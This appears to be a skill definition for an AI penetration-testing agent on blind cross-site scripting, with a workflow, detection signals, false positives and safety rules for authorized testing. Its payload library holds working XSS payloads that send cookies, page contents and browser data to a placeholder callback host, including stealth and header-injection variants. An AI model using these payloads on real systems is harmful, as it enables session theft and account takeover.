---
skill: blind-xss
name: Blind Cross-Site Scripting Testing
version: 1.0.0
category: xss
severity: high
owasp: [A03:2021]
cwe: [CWE-79]
tags: [vapt, xss, blind, oob, stored]
inputs: [target, endpoints, parameter, collaborator]
outputs: [findings.json, poc/, evidence/]
---

# Blind XSS

## Purpose
Detect XSS that executes in a context the attacker cannot directly observe —
admin panels, back-office dashboards, log viewers, support tickets, email
clients — via out-of-band callbacks.

## When to Use
- Stored inputs rendered only to admins or internal users.
- Contact forms, support tickets, feedback, reviews, user-agent, referer,
  headers, log fields.
- Any endpoint where the read-side view is not accessible to the tester.
- Inputs rendered in PDF/CSV exports, email templates, or log aggregators.

## Preconditions & Signals
- Write endpoint persists user input.
- Read-side view is internal/admin/not visible to attacker.
- No server-side sanitisation.
- Input appears in a place a browser will render (HTML, email, PDF viewer).

## Agent Workflow
1. **Identify blind-write endpoints** — contact forms, tickets, reviews,
   profile fields, headers (`User-Agent`, `Referer`, `X-Forwarded-For`),
   log-generating endpoints.
2. **Deploy callback infrastructure** — `interactsh` or Burp Collaborator.
3. **Inject blind payload** — payload that calls back on execution, with
   a unique identifier per endpoint/parameter.
4. **Wait and monitor** — poll the collaborator for callbacks (DNS, HTTP,
   SMTP). Give admins time to view the data (hours, sometimes days).
5. **Correlate** — map callback ID → endpoint → parameter.
6. **Confirm execution** — callback contains browser data (cookie, UA, DOM
   excerpt) proving JS ran.
7. **Escalate** — if callback includes admin cookie, report as critical; do
   not use the cookie yourself.
8. **Evidence** — payload, write request, callback log with timestamp,
   extracted data.

## Payload Library

**Basic OOB payloads**
```html
<script src="https://COLLAB/xss.js"></script>
<img src="https://COLLAB/pixel">
<svg onload="fetch('https://COLLAB/'+document.domain)">
```

**Cookie exfil (canary only)**
```html
<script>fetch('https://COLLAB/?c='+btoa(document.cookie))</script>
<img src="https://COLLAB/?c="+document.cookie>
```

**DOM excerpt exfil**
```html
<script>fetch('https://COLLAB/?d='+btoa(document.body.innerHTML.substring(0,200)))</script>
```

**Full context exfil**
```html
<script>
fetch('https://COLLAB/?u='+encodeURIComponent(location.href)
  +'&c='+encodeURIComponent(document.cookie)
  +'&ua='+encodeURIComponent(navigator.userAgent));
</script>
```

**Stealth — delayed / conditional**
```html
<script>
setTimeout(function(){new Image().src='https://COLLAB/ping';},1000);
</script>
```

**Header-based blind**
```
User-Agent: Mozilla/5.0 <script src="https://COLLAB/ua"></script>
Referer: https://target/ <img src="https://COLLAB/ref">
X-Forwarded-For: 1.1.1.1 <script src="https://COLLAB/xff"></script>
```

**Log-viewer payload (often bypasses filters)**
```html
<img src=x onerror="fetch('https://COLLAB/?c='+btoa(document.cookie))">
```

**Email-template payload**
```html
<img src="https://COLLAB/email" width="1" height="1">
```

**PDF export payload**
```html
<svg onload="fetch('https://COLLAB/pdf')">
```

**Unique IDs per endpoint**
```
https://COLLAB/<endpoint_id>/<param_id>/<random>
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| OOB callback with attacker payload ID | Blind XSS confirmed |
| Callback contains document.cookie | Confirmed, high impact |
| Callback from admin UA | Confirmed, admin context |
| Callback from email client | Confirmed, email XSS |
| No callback after 24–72h | Likely not exploitable |

## False Positives
- Callback from a security scanner or the tester's own browser.
- Callback from a cached email preview bot that doesn't execute JS.
- Callback from a link-preview bot (Slack, Teams) that fetches images but
  not JS.
- Callback to a URL that echoes data without JS execution.

## Tooling
`interactsh-client`, `Burp Collaborator`, `XSS Hunter` (self-hosted),
`ezXSS` (self-hosted), `Playwright` (for local validation), `nuclei -t xss`.

## Reporting
Write endpoint, parameter, payload, callback log with timestamp, extracted
data (canary), impact (admin takeover, data disclosure), CVSS (high/critical).

## Safety & Rules
- Authorized scope only.
- Use a unique canary per test; never exfiltrate real user cookies.
- Do not log into any admin panel discovered — report only.
- Clean up stored payloads after confirmation.
- If a real admin cookie is captured, report it immediately and destroy it.
- Monitor callbacks continuously; do not leave payloads live indefinitely.
- Log all injected payloads with timestamps.

## References
- OWASP: "Blind XSS"
- CWE-79
- PortSwigger: "Blind XSS"
- XSS Hunter / ezXSS documentation